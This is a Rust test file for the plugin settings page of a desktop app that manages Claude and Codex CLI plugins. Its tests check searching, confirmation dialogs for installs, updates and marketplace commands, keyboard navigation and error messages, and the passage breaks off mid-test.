use super::*;
use crate::plugins::tests::Fixture;

const SIZE: [u32; 2] = [1240, 900];

/// The page with stand-in CLIs, after both have sent their lists.
pub(super) fn opened(
    prepare: impl Fn(&Path),
) -> Result<(Fixture, tempfile::TempDir, App, Context)> {
    let f = Fixture::new()?;
    prepare(f.path());
    let (dir, mut app, ctx) = app()?;
    ctx.enable_accesskit();
    app.setup.info = f.providers.clone();
    // A change checks the CLI again, which must not find the installed one.
    app.setup.environment.fixture = Some(f.path().to_owned());
    app.dialog = Dialog::Plugins;
    settled(&mut app, &ctx, SIZE, 0.);
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    Ok((f, dir, app, ctx))
}

/// The page as someone sees it who does not hurry.
fn look(app: &mut App, ctx: &Context) -> egui::FullOutput {
    look_at(app, ctx, SIZE)
}
fn look_at(app: &mut App, ctx: &Context, size: [u32; 2]) -> egui::FullOutput {
    let now = ctx.input(|i| i.time);
    settled(app, ctx, size, now + 0.1);
    render(app, ctx, size, now + 1.2);
    render(app, ctx, size, now + 1.3)
}

/// Press a button and wait until what it started is done.
fn press(app: &mut App, ctx: &Context, name: &str) -> egui::FullOutput {
    let out = look(app, ctx);
    let at = node(&out, name).unwrap_or_else(|| panic!("Missing {name}"));
    let out = tap(app, ctx, SIZE, at, egui::PointerButton::Primary);
    if let Some(which) = asked(&out) {
        picture(app, ctx, which);
    }
    let now = ctx.input(|i| i.time);
    render(app, ctx, SIZE, now + 0.13);
    wait_while(app, ctx, |app| app.plugins.busy());
    look(app, ctx)
}

/// Whether the app asks its renderer for a picture of the window.
fn asked(out: &egui::FullOutput) -> Option<egui::UserData> {
    let mut commands = out.viewport_output.values().flat_map(|v| &v.commands);
    commands.find_map(|command| match command {
        egui::ViewportCommand::Screenshot(which) => Some(which.clone()),
        _ => None,
    })
}
fn picture(app: &mut App, ctx: &Context, user_data: egui::UserData) -> egui::FullOutput {
    let now = ctx.input(|i| i.time);
    let window = ColorImage::filled(SIZE.map(|side| side as usize), Color32::GRAY);
    let picture = egui::Event::Screenshot {
        viewport_id: egui::ViewportId::ROOT,
        user_data,
        image: window.into(),
    };
    frame(app, ctx, SIZE, now + 0.01, vec![picture])
}

fn node(out: &egui::FullOutput, name: &str) -> Option<egui::Pos2> {
    let update = out.platform_output.accesskit_update.as_ref().unwrap();
    let mut nodes = update.nodes.iter();
    let (_, node) =
        nodes.find(|(_, node)| node.label() == Some(name) && node.bounds().is_some())?;
    let r = node.bounds()?;
    Some(egui::pos2(
        (r.x0 + r.x1) as f32 / 2.,
        (r.y0 + r.y1) as f32 / 2.,
    ))
}

fn named(out: &egui::FullOutput, name: &str) -> bool {
    node(out, name).is_some()
}

/// Whether a screen reader says this text, which is no button.
fn said(out: &egui::FullOutput, text: &str) -> bool {
    let update = out.platform_output.accesskit_update.as_ref().unwrap();
    let mut nodes = update.nodes.iter();
    nodes.any(|(_, node)| node.value() == Some(text))
}

/// Whether some name in the tree starts like this.
fn starts(out: &egui::FullOutput, name: &str) -> bool {
    let update = out.platform_output.accesskit_update.as_ref().unwrap();
    let mut nodes = update.nodes.iter();
    nodes.any(|(_, node)| node.label().is_some_and(|label| label.starts_with(name)))
}

/// Press what starts a change, see the question and answer it.
fn turn(app: &mut App, ctx: &Context, button: &str, ask: &str, yes: &str) -> egui::FullOutput {
    let out = press(app, ctx, button);
    assert!(shows(&out, ask), "{ask}");
    press(app, ctx, yes)
}

fn state(dir: &Path, on: &[(&str, bool)]) {
    let state: HashMap<_, _> = on.iter().copied().collect();
    let text = serde_json::to_string(&state).unwrap();
    std::fs::write(dir.join("claude-state.json"), text).unwrap();
}

#[test]
fn each_cli_has_its_section_and_the_lists_are_searched() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    let out = look(&mut app, &ctx);
    // Nothing but what comes with Claude is installed, and that is folded away.
    label_pos(&out, "1 built in");
    assert!(!shows(&out, "tidy") && !shows(&out, "Notes"));
    label_pos(&out, "Also applies outside initd.");
    label_pos(&press(&mut app, &ctx, "1 built in"), "tidy");
    let out = press(&mut app, &ctx, "Browse");
    for name in ["Notes · Claude", "Notes · Codex", "calendar · Claude"] {
        assert!(named(&out, name), "{name}");
    }
    assert!(named(&out, "Blocked · Codex · Not available"));
    app.plugins.search("NOTES keep");
    let out = look(&mut app, &ctx);
    assert!(named(&out, "Notes · Claude") && !starts(&out, "calendar"));
    label_pos(&out, "No match");
    Ok(())
}

#[test]
fn nothing_changes_before_the_second_click() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "Mail · Codex");
    let out = look(&mut app, &ctx);
    // What it adds is there before anyone installs it, and the names on request.
    label_pos(&out, "1 skill, 1 server");
    label_pos(&out, "OpenAI’s catalogue");
    assert!(!shows(&out, "Skills · draft"));
    let out = press(&mut app, &ctx, "Adds · 1 skill, 1 server");
    label_pos(&out, "Skills · draft");
    label_pos(&out, "MCP servers · mail");
    let out = press(&mut app, &ctx, "By · Example");
    assert!(shows(&out, "mail@curated") && !shows(&out, "Skills · draft"));
    press(&mut app, &ctx, "Back to settings");
    // The question says it as well, for someone who never opened the page.
    let out = press(&mut app, &ctx, "Install · Mail · Codex");
    label_pos(&out, "Install Mail for Codex?");
    label_pos(&out, "1 skill, 1 server");
    label_pos(&out, "mail@curated · OpenAI’s catalogue");
    label_pos(&out, "Example");
    assert!(mentions(&out, "can run code on this computer"));
    label_pos(&out, "Also applies outside initd.");
    let out = press(&mut app, &ctx, "Cancel");
    assert!(!shows(&out, "Install Mail for Codex?"));
    assert!(BOTH.iter().all(|p| f.calls(*p).is_empty()));
    Ok(())
}

#[test]
fn a_page_shows_the_plugin_of_both_and_goes_back_to_the_list() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("notes@directory", true)]);
        std::fs::write(dir.join("filler"), "60").unwrap();
    })?;
    // Far down in the list.
    app.plugins.browse(true);
    let out = look(&mut app, &ctx);
    click(&mut app, &ctx, SIZE, label_pos(&out, "Show more"));
    let out = look(&mut app, &ctx);
    let over = label_pos(&out, "calendar") + egui::vec2(0., 60.);
    for _ in 0..2 {
        let now = ctx.input(|i| i.time);
        frame(
            &mut app,
            &ctx,
            SIZE,
            now + 0.1,
            scroll(over, egui::vec2(0., -300.)),
        );
    }
    let out = look(&mut app, &ctx);
    let row = "filler-20 · Claude";
    let before = node(&out, row).unwrap();
    assert!((200. ..800.).contains(&before.y), "{before:?}");
    // A press that comes with the way there would drag the list along.
    let go = |app: &mut App, to| {
        let now = ctx.input(|i| i.time);
        frame(
            app,
            &ctx,
            SIZE,
            now + 0.1,
            vec![egui::Event::PointerMoved(to)],
        );
        click(app, &ctx, SIZE, to);
    };
    go(&mut app, before);
    let out = look(&mut app, &ctx);
    assert!(named(&out, "Back to settings") && named(&out, "By · Not stated"));
    // Each of the ways back leaves the settings open and the list where it was.
    let beside = egui::pos2(24., 450.);
    let ways: [&dyn Fn(&mut App); 4] = [
        &|app| {
            press(app, &ctx, "Back to settings");
        },
        &|app| {
            click(app, &ctx, SIZE, beside);
        },
        &|app| {
            click(app, &ctx, SIZE, egui::pos2(4., 450.));
        },
        &|app| {
            let now = ctx.input(|i| i.time);
            frame(app, &ctx, SIZE, now + 0.1, vec![key(Key::Escape)]);
        },
    ];
    for back in ways {
        assert!(app.plugins.opened());
        back(&mut app);
        assert!(!app.plugins.opened() && app.dialog == Dialog::Plugins);
        let out = look(&mut app, &ctx);
        assert_eq!(node(&out, row), Some(before));
        go(&mut app, before);
        look(&mut app, &ctx);
        // A click on the page itself does nothing.
        click(&mut app, &ctx, SIZE, egui::pos2(620., 700.));
    }
    press(&mut app, &ctx, "Back to settings");
    // The other one is offered on the same page, and nothing was fetched for it.
    app.plugins.browse(false);
    press(&mut app, &ctx, "Notes · Claude · On · Sign-in needed");
    let out = look(&mut app, &ctx);
    for name in [
        "Notes in Claude",
        "Install · Notes · Codex",
        "Remove Notes from Claude…",
    ] {
        assert!(named(&out, name), "{name}");
    }
    assert_eq!(count(&out, "Adds"), 1);
    label_pos(&out, "1.0.0");
    let out = press(&mut app, &ctx, "Install · Notes · Codex");
    label_pos(&out, "Install Notes for Codex?");
    let out = press(&mut app, &ctx, "Install");
    assert!(named(&out, "Notes in Codex") && count(&out, "Adds") == 2);
    assert!(f.calls(Provider::Codex).starts_with("plugin/install"));
    Ok(())
}

#[test]
fn a_still_picture_of_the_settings_stands_behind_the_page() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    app.plugins.browse(true);
    let out = look(&mut app, &ctx);
    let at = node(&out, "Mail · Codex").unwrap();
    let ask = |app: &mut App| {
        let out = tap(app, &ctx, SIZE, at, egui::PointerButton::Primary);
        asked(&out).expect("No picture was asked for")
    };
    let old = ask(&mut app);
    app.close_plugin(&ctx);
    look(&mut app, &ctx);
    ask(&mut app);
    // One that was asked for before is not of this list, so it is only dimmed.
    picture(&mut app, &ctx, old);
    let out = look(&mut app, &ctx);
    assert!(named(&out, "Back to settings") && named(&out, "calendar · Claude"));
    app.close_plugin(&ctx);
    look(&mut app, &ctx);
    let new = ask(&mut app);
    picture(&mut app, &ctx, new);
    let out = look(&mut app, &ctx);
    assert!(named(&out, "Back to settings") && !named(&out, "calendar · Claude"));
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    // It asks for no more frames, and for no more pictures.
    let out = look(&mut app, &ctx);
    assert!(asked(&out).is_none());
    let causes = ctx.repaint_causes();
    let page = |file: &str| {
        ["sheet", "page", "plugins"]
            .iter()
            .any(|n| file.contains(n))
    };
    assert!(!causes.iter().any(|cause| page(cause.file)), "{causes:?}");
    // With another window size it no longer fits, so the settings themselves are there.
    let out = look_at(&mut app, &ctx, [900, 700]);
    assert!(named(&out, "Back to settings") && named(&out, "calendar · Claude"));
    Ok(())
}

#[test]
fn one_question_installs_the_same_plugin_for_both() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    let out = press(&mut app, &ctx, "Install · Notes · Claude");
    label_pos(&out, "Install Notes for Claude?");
    label_pos(&out, "Hook Stop: ./save.sh");
    let why = "Both say their website is github.com/example/notes, which nobody checks. Compare the publishers first.";
    assert!(!mentions(&out, why));
    let out = press(&mut app, &ctx, "Also for Codex");
    label_pos(&out, "Install Notes for both?");
    label_pos(&out, why);
    assert!(mentions(&out, "notes@directory · "));
    assert!(mentions(&out, "notes@curated · OpenAI’s catalogue"));
    // It can be taken out again.
    let out = press(&mut app, &ctx, "Also for Codex");
    assert!(shows(&out, "Install Notes for Claude?") && !mentions(&out, "notes@curated"));
    press(&mut app, &ctx, "Also for Codex");
    assert!(BOTH.iter().all(|p| f.calls(*p).is_empty()));
    let out = press(&mut app, &ctx, "Install both");
    assert!(!mentions(&out, "Installed."));
    assert!(
        f.calls(Provider::Claude)
            .starts_with("install notes@directory")
    );
    assert!(f.calls(Provider::Codex).starts_with("plugin/install"));
    let out = press(&mut app, &ctx, "Installed");
    assert!(starts(&out, "Notes · Claude · On") && starts(&out, "Notes · Codex · On"));
    Ok(())
}

#[test]
fn a_name_in_both_lists_is_only_a_hint() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    press(&mut app, &ctx, "calendar · Claude");
    let out = press(&mut app, &ctx, "By · First");
    label_pos(&out, "Codex has another plugin with this name · Example");
    assert!(!named(&out, "Install · Calendar · Codex"));
    press(&mut app, &ctx, "Back to settings");
    let out = press(&mut app, &ctx, "Install · calendar · Claude");
    assert!(shows(&out, "Install calendar for Claude?") && !mentions(&out, "Also for"));
    Ok(())
}

#[test]
fn an_installed_plugin_is_turned_off_and_on_and_removed() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    let ask = "Install Mail for Codex?";
    let out = turn(&mut app, &ctx, "Install · Mail · Codex", ask, "Install");
    assert!(named(&out, "Mail · Codex · Installed") && !starts(&out, "Install · Mail"));
    // The plugin works with an account, which has its own page.
    label_pos(&out, "Mail · Sign-in needed");
    let out = press(&mut app, &ctx, "Installed");
    assert!(named(&out, "Mail · Codex · On") && !shows(&out, "Off"));
    let ask = "Turn off Mail in Codex?";
    let out = turn(&mut app, &ctx, "Mail in Codex", ask, "Turn off");
    assert!(named(&out, "Mail · Codex · Off") && shows(&out, "Off"));
    let ask = "Turn on Mail in Codex?";
    let out = turn(&mut app, &ctx, "Mail in Codex", ask, "Turn on");
    assert!(named(&out, "Mail · Codex · On"));
    // From the menu, and from its page.
    press(&mut app, &ctx, "More · Mail · Codex");
    let ask = "Remove Mail from Codex?";
    label_pos(&press(&mut app, &ctx, "Remove…"), ask);
    press(&mut app, &ctx, "Cancel");
    press(&mut app, &ctx, "Mail · Codex · On");
    let out = turn(&mut app, &ctx, "Remove Mail from Codex…", ask, "Remove");
    // There is nothing left to show about it.
    assert!(!app.plugins.opened() && !starts(&out, "Mail · Codex"));
    // What comes with the CLI can only be turned off.
    press(&mut app, &ctx, "1 built in");
    let out = press(&mut app, &ctx, "tidy · Claude · On");
    assert!(said(&out, "From · Claude Code") && !starts(&out, "Remove"));
    press(&mut app, &ctx, "Back to settings");
    press(&mut app, &ctx, "More · tidy · Claude");
    assert!(!starts(&look(&mut app, &ctx), "Remove"));
    let ask = "Turn off tidy in Claude?";
    let out = turn(&mut app, &ctx, "tidy in Claude", ask, "Turn off");
    assert!(named(&out, "tidy · Claude · Off"));
    Ok(())
}

#[test]
fn an_update_is_offered_after_a_check_and_says_what_is_new() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("notes@directory", true)]);
        std::fs::write(dir.join("fresh"), r#"{"notes":"1.1.0"}"#).unwrap();
    })?;
    let out = look(&mut app, &ctx);
    // The copy on this computer is not an answer yet.
    assert!(!starts(&out, "Update") && !shows(&out, "Up to date"));
    let out = press(&mut app, &ctx, "Check for updates");
    label_pos(&out, "1 update");
    // One has its own button.
    assert!(!starts(&out, "Update all"));
    let out = press(&mut app, &ctx, "Update to 1.1.0 · Notes · Claude");
    label_pos(&out, "Update Notes in Claude?");
    label_pos(&out, "1.0.0 → 1.1.0");
    label_pos(&out, "New hooks");
    label_pos(&out, "Hook SessionStart: ./sync.sh");
    let files = "Scripts and other files can still differ";
    label_pos(&out, files);
    // What was there before is not new.
    assert!(!shows(&out, "Hook Stop: ./save.sh"));
    assert!(f.calls(Provider::Claude).is_empty());
    let out = press(&mut app, &ctx, "Update");
    label_pos(&out, "Up to date");
    assert!(!starts(&out, "Update"));
    assert_eq!(
        f.calls(Provider::Claude),
        "update notes@directory --scope user --json\n"
    );
    Ok(())
}

#[test]
fn an_update_without_new_parts_says_so() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("notes@directory", false)]);
        std::fs::write(dir.join("fresh"), r#"{"notes":"1.1.0"}"#).unwrap();
        std::fs::write(dir.join("nothing-new"), "").unwrap();
    })?;
    press(&mut app, &ctx, "Check for updates");
    let out = press(&mut app, &ctx, "Update to 1.1.0 · Notes · Claude");
    assert!(mentions(&out, "No new parts or commands"));
    let out = press(&mut app, &ctx, "Update");
    assert!(starts(&out, "Notes · Claude · Off"));
    Ok(())
}

#[test]
fn an_update_that_could_not_be_compared_never_says_nothing_is_new() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("notes@directory", false)]);
        std::fs::write(dir.join("fresh"), r#"{"notes":"1.1.0"}"#).unwrap();
        std::fs::write(dir.join("nothing-new"), "").unwrap();
        let row = r#"[{"name":"notes","displayName":"Notes","description":"","source":"./notes","hooks":"./more.json"}]"#;
        std::fs::write(dir.join("extra"), row).unwrap();
    })?;
    press(&mut app, &ctx, "Check for updates");
    let out = press(&mut app, &ctx, "Update to 1.1.0 · Notes · Claude");
    assert!(!mentions(&out, "No new parts or commands"));
    assert!(mentions(
        &out,
        "Its marketplace also sets hooks for it, which could not be compared."
    ));
    Ok(())
}

#[test]
fn an_update_without_a_version_is_gone_once_it_is_installed() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("plain@directory", true)]);
        for file in ["versions", "later"] {
            let id = if file == "later" {
                "plain"
            } else {
                "plain@directory"
            };
            std::fs::write(dir.join(file), format!(r#"{{"{id}":"unknown"}}"#)).unwrap();
        }
        for name in ["plain", "other"] {
            std::fs::create_dir_all(dir.join("market").join(name)).unwrap();
        }
        std::fs::write(dir.join("market/other/new"), "").unwrap();
        let row = r#"[{"name":"plain","description":"","source":"./other"}]"#;
        std::fs::write(dir.join("extra"), row).unwrap();
    })?;
    label_pos(&press(&mut app, &ctx, "Check for updates"), "1 update");
    let ask = "Update plain in Claude?";
    let out = turn(&mut app, &ctx, "Update · plain · Claude", ask, "Update");
    assert_eq!(f.calls(Provider::Claude).lines().count(), 1);
    label_pos(&out, "Up to date");
    assert!(!starts(&out, "Update"));
    std::fs::write(f.path().join("market/plain/new"), "")?;
    label_pos(&press(&mut app, &ctx, "Check for updates"), "Up to date");
    Ok(())
}

#[test]
fn up_to_date_needs_a_recent_answer_of_the_marketplaces() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| state(dir, &[("notes@directory", true)]))?;
    label_pos(&press(&mut app, &ctx, "Check for updates"), "Up to date");
    // There is something new, and the marketplaces do not answer.
    std::fs::write(f.path().join("offline"), "")?;
    std::fs::remove_file(f.path().join("refreshed"))?;
    std::fs::write(f.path().join("fresh"), r#"{"notes":"1.1.0"}"#)?;
    let out = press(&mut app, &ctx, "Check for updates");
    assert!(mentions(&out, "could not ask every marketplace"));
    assert!(!shows(&out, "Up to date"));
    label_pos(&out, "Checked just now");
    // An old answer counts no more either.
    let file = app.store.dir.join("plugins-claude.json");
    let mut list: serde_json::Value = serde_json::from_slice(&std::fs::read(&file)?)?;
    list["checked"] = (list["checked"].as_i64().unwrap() - 30 * 86400).into();
    std::fs::write(&file, list.to_string())?;
    app.plugins = Default::default();
    look(&mut app, &ctx);
    wait_while(&mut app, &ctx, |app| app.plugins.busy());
    let out = look(&mut app, &ctx);
    assert!(!shows(&out, "Up to date"));
    label_pos(&out, "Checked 30 days ago");
    // What was found stays when the list fails later.
    std::fs::remove_file(f.path().join("offline"))?;
    label_pos(&press(&mut app, &ctx, "Check for updates"), "1 update");
    std::fs::write(f.path().join("nolist"), "")?;
    let out = press(&mut app, &ctx, "Check for updates");
    assert!(mentions(&out, "could not list its plugins"));
    label_pos(&out, "1 update");
    assert!(starts(&out, "Update to 1.1.0"));
    Ok(())
}

#[test]
fn the_button_does_what_it_says_when_a_server_waits() -> Result<()> {
    for on in [false, true] {
        let (_f, _dir, mut app, ctx) = opened(|dir| state(dir, &[("builder@directory", on)]))?;
        press(&mut app, &ctx, "Check for updates");
        let server = crate::plugins::Server {
            name: "plugin:builder:builder".into(),
            plugin: Some("builder".into()),
        };
        let event = crate::ui::plugins::Event::Servers(Ok(vec![server]));
        app.plugin_event(&ctx, Provider::Claude, event);
        let row = if on { "On · Sign-in needed" } else { "Off" };
        let out = press(&mut app, &ctx, &format!("builder · Claude · {row}"));
        let button = "Check for update · builder · Claude";
        assert_eq!(named(&out, button), !on);
        assert_eq!(named(&out, "Sign in · builder · Claude"), on);
        if !on {
            press(&mut app, &ctx, button);
            assert!(app.plugins.asking());
        }
    }
    Ok(())
}

#[test]
fn update_all_lists_every_plugin_first() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| {
        let on = ["notes@directory", "helper@directory", "deeper@directory"];
        state(dir, &on.map(|id| (id, true)));
        let fresh = r#"{"notes":"1.1.0","helper":"2.0.0"}"#;
        std::fs::write(dir.join("fresh"), fresh).unwrap();
    })?;
    press(&mut app, &ctx, "Check for updates");
    let out = press(&mut app, &ctx, "Update all plugins in Claude…");
    label_pos(&out, "Update 2 plugins in Claude?");
    for text in ["1.0.0 → 1.1.0", "1.0.0 → 2.0.0"] {
        label_pos(&out, text);
    }
    assert!(mentions(&out, "helper@directory · ") && !mentions(&out, "deeper@directory · "));
    // The second one changes in the marketplace before it has its turn, and the first is fine.
    std::fs::write(f.path().join("market/helper/new"), "")?;
    assert!(f.calls(Provider::Claude).is_empty());
    let out = press(&mut app, &ctx, "Update all");
    let calls = f.calls(Provider::Claude);
    assert_eq!(calls, "update notes@directory --scope user --json\n");
    assert!(!mentions(&out, "Notes · "));
    assert!(mentions(
        &out,
        "helper · The marketplace changed it just now."
    ));
    // It is offered again as it is now.
    let ask = "Update helper in Claude?";
    let out = turn(
        &mut app,
        &ctx,
        "Update to 2.0.0 · helper · Claude",
        ask,
        "Update",
    );
    label_pos(&out, "Up to date");
    assert_eq!(times(&f, Provider::Claude), 2);
    Ok(())
}

#[test]
fn what_initd_cannot_compare_is_checked_from_the_menu() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("builder@directory", true)]);
    })?;
    let out = press(&mut app, &ctx, "Check for updates");
    assert!(!starts(&out, "Update") && !shows(&out, "Up to date"));
    press(&mut app, &ctx, "More · builder · Claude");
    let out = press(&mut app, &ctx, "Check for update…");
    label_pos(&out, "Update builder in Claude?");
    assert!(mentions(&out, "Not known if there is something new."));
    // The marketplace updates it with a command, which has a question of its own.
    let out = press(&mut app, &ctx, "Update");
    label_pos(&out, "Run a command to update builder?");
    label_pos(&out, "make it --now");
    assert!(!f.calls(Provider::Claude).contains("--accept-command"));
    let out = press(&mut app, &ctx, "Run and update");
    label_pos(&out, "builder · Nothing new.");
    Ok(())
}

#[test]
fn a_marketplace_that_does_not_answer_is_named() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|dir| {
        state(dir, &[("notes@directory", true)]);
        std::fs::write(dir.join("offline"), "").unwrap();
    })?;
    let out = press(&mut app, &ctx, "Check for updates");
    assert!(mentions(
        &out,
        "could not ask every marketplace for new versions"
    ));
    // The list is still the old one, and claims nothing.
    assert!(!shows(&out, "Up to date"));
    assert!(starts(&out, "Notes · Claude · On"));
    Ok(())
}

#[test]
fn rows_switches_and_menus_work_from_the_keyboard() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|dir| state(dir, &[("notes@directory", true)]))?;
    let focused = |out: &egui::FullOutput| {
        let update = out.platform_output.accesskit_update.as_ref().unwrap();
        let mut nodes = update.nodes.iter();
        let (_, node) = nodes.find(|(id, _)| *id == update.focus).unwrap();
        (node.label().unwrap_or_default().to_owned(), node.clone())
    };
    let go = |app: &mut App, what: Key| {
        let now = ctx.input(|i| i.time);
        frame(app, &ctx, SIZE, now + 0.1, stroke(what));
        wait_while(app, &ctx, |app| app.plugins.busy());
        look(app, &ctx)
    };
    let walk = |app: &mut App, name: &str| {
        for _ in 0..60 {
            if focused(&look(app, &ctx)).0 == name {
                return;
            }
            go(app, Key::Tab);
        }
        panic!("Tab does not reach {name}");
    };
    look(&mut app, &ctx);
    let row = "Notes · Claude · On · Sign-in needed";
    walk(&mut app, row);
    let out = go(&mut app, Key::Enter);
    label_pos(&out, "2 skills, 1 hook, 1 server");
    // The page takes the keyboard, and keeps it.
    assert_eq!(focused(&out).0, "Back to settings");
    let adds = "Adds · 2 skills, 1 hook, 1 server";
    walk(&mut app, adds);
    assert_eq!(focused(&look(&mut app, &ctx)).1.is_expanded(), Some(false));
    let out = go(&mut app, Key::Enter);
    label_pos(&out, "Skills · write, find");
    assert_eq!(focused(&out).1.is_expanded(), Some(true));
    walk(&mut app, "Notes in Claude");
    let out = go(&mut app, Key::Space);
    label_pos(&out, "Turn off Notes in Claude?");
    // One step back at a time, and then on the same row again.
    let out = go(&mut app, Key::Escape);
    assert!(!app.plugins.asking() && app.plugins.opened());
    assert_eq!(focused(&out).0, "Notes in Claude");
    let out = go(&mut app, Key::Escape);
    assert!(!app.plugins.opened() && app.dialog == Dialog::Plugins);
    assert_eq!(focused(&out).0, row);
    // The sign-in of its server, the switch and the menu come next.
    go(&mut app, Key::Tab);
    assert_eq!(focused(&look(&mut app, &ctx)).0, "Sign in · Notes · Claude");
    let out = go(&mut app, Key::Tab);
    let (name, switch) = focused(&out);
    assert_eq!(name, "Notes in Claude");
    assert_eq!(switch.toggled(), Some(egui::accesskit::Toggled::True));
    let out = go(&mut app, Key::Space);
    label_pos(&out, "Turn off Notes in Claude?");
    // The question takes the keyboard, and Escape gives it back without closing the page.
    assert_eq!(focused(&out).0, "Cancel");
    let out = go(&mut app, Key::Escape);
    assert!(!app.plugins.asking() && app.dialog == Dialog::Plugins);
    assert_eq!(focused(&out).0, "Notes in Claude");
    go(&mut app, Key::Tab);
    assert_eq!(focused(&look(&mut app, &ctx)).0, "More · Notes · Claude");
    go(&mut app, Key::Space);
    walk(&mut app, "Remove…");
    let out = go(&mut app, Key::Enter);
    label_pos(&out, "Remove Notes from Claude?");
    go(&mut app, Key::Enter);
    assert!(!app.plugins.asking() && f.calls(Provider::Claude).is_empty());
    Ok(())
}

/// The question puts the keyboard on Cancel, and Cancel puts it on the switch again.
#[test]
fn a_held_key_asks_or_cancels_once() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|dir| state(dir, &[("notes@directory", true)]))?;
    let focused = |out: &egui::FullOutput| {
        let update = out.platform_output.accesskit_update.as_ref().unwrap();
        let mut nodes = update.nodes.iter();
        let node = nodes.find(|(id, _)| *id == update.focus);
        node.is_some_and(|(_, node)| node.label() == Some("Notes in Claude"))
    };
    while !focused(&look(&mut app, &ctx)) {
        let now = ctx.input(|i| i.time);
        frame(&mut app, &ctx, SIZE, now + 0.1, stroke(Key::Tab));
    }
    for (key, asks) in [(Key::Space, true), (Key::Enter, false), (Key::Enter, true)] {
        for wait in [0.1, 0.4].into_iter().chain([0.03; 60]) {
            let now = ctx.input(|i| i.time);
            let down = key_with(key, true, Default::default());
            frame(&mut app, &ctx, SIZE, now + wait, vec![down]);
            assert_eq!(app.plugins.asking(), asks, "{key:?}");
        }
        let now = ctx.input(|i| i.time);
        let up = key_with(key, false, Default::default());
        frame(&mut app, &ctx, SIZE, now + 0.01, vec![up]);
    }
    Ok(())
}

#[test]
fn the_keyboard_brings_a_row_beyond_the_edge_into_view() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    let size = [790, 570];
    press(&mut app, &ctx, "Browse");
    let last = "Blocked · Codex · Not available";
    let out = look_at(&mut app, &ctx, size);
    assert!(node(&out, last).unwrap().y > 540.);
    for _ in 0..80 {
        let now = ctx.input(|i| i.time);
        frame(&mut app, &ctx, size, now + 0.1, vec![key(Key::Tab)]);
        let out = look_at(&mut app, &ctx, size);
        let update = out.platform_output.accesskit_update.as_ref().unwrap();
        let mut nodes = update.nodes.iter();
        let (_, node) = nodes.find(|(id, _)| *id == update.focus).unwrap();
        if node.label() == Some(last) {
            label_pos(&out, "Blocked");
            return Ok(());
        }
    }
    panic!("Tab does not reach the last row");
}

#[test]
fn the_keyboard_goes_on_in_the_question_about_a_command() -> Result<()> {
    let (_f, _dir, mut app, ctx) = opened(|_| ())?;
    app.plugins.browse(true);
    let focused = |out: &egui::FullOutput| {
        let update = out.platform_output.accesskit_update.as_ref().unwrap();
        let mut nodes = update.nodes.iter();
        let node = nodes.find(|(id, _)| *id == update.focus);
        node.and_then(|(_, node)| node.label().map(str::to_owned))
    };
    let go = |app: &mut App, events: Vec<egui::Event>| {
        let now = ctx.input(|i| i.time);
        frame(app, &ctx, SIZE, now + 0.1, events);
        wait_while(app, &ctx, |app| app.plugins.busy());
        look(app, &ctx)
    };
    let to = |app: &mut App, name: &str| {
        for _ in 0..60 {
            if focused(&go(app, stroke(Key::Tab))).as_deref() == Some(name) {
                return;
            }
        }
        panic!("Tab does not reach {name}");
    };
    to(&mut app, "Install · builder · Claude");
    let out = go(&mut app, stroke(Key::Enter));
    assert_eq!(focused(&out).as_deref(), Some("Cancel"));
    to(&mut app, "Install");
    let out = go(&mut app, stroke(Key::Enter));
    label_pos(&out, "Run a command to install builder?");
    assert_eq!(focused(&out).as_deref(), Some("Cancel"));
    let out = go(&mut app, stroke(Key::Enter));
    assert!(!app.plugins.asking());
    assert_eq!(focused(&out).as_deref(), Some("Install · builder · Claude"));
    Ok(())
}

#[test]
fn a_marketplace_command_is_shown_and_needs_its_own_yes() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    let out = press(&mut app, &ctx, "Install · builder · Claude");
    // The title can be anything, and this is the name that counts.
    assert!(mentions(&out, "builder@directory · Runs make it"));
    label_pos(&out, "Not stated");
    assert!(mentions(
        &out,
        "known only after its command has installed it"
    ));
    let out = press(&mut app, &ctx, "Install");
    label_pos(&out, "Run a command to install builder?");
    label_pos(&out, "make it --now");
    assert!(!starts(&out, "builder · Claude · Installed"));
    assert!(!f.calls(Provider::Claude).contains("--accept-command"));
    let out = press(&mut app, &ctx, "Run and install");
    assert!(named(&out, "builder · Claude · Installed"));
    Ok(())
}

#[test]
fn a_failure_and_a_refusal_are_explained() -> Result<()> {
    let (f, _dir, mut app, ctx) = opened(|_| ())?;
    press(&mut app, &ctx, "Browse");
    let ask = "Install broken for Claude?";
    let out = turn(&mut app, &ctx, "Install · broken · Claude", ask, "Install");
    label_pos(&out, "broken · No such version");
    assert!(starts(&out, "Install · broken"));
    let out = press(&mut app, &ctx, "Blocked · Codex · Not available");
    label_pos(&out, "Your plan does not include it.");
    assert!(!starts(&out, "Install · Blocked"));
    press(&mut app, &ctx, "Back to settings");
    // A CLI that could not be checked is never changed.
    wait_while(&mut app, &ctx, |app| app.setup.checking[0]);
    press(&mut app, &ctx, "Install · calendar · Claude");
    app.setup.info[0].fingerprint = None;
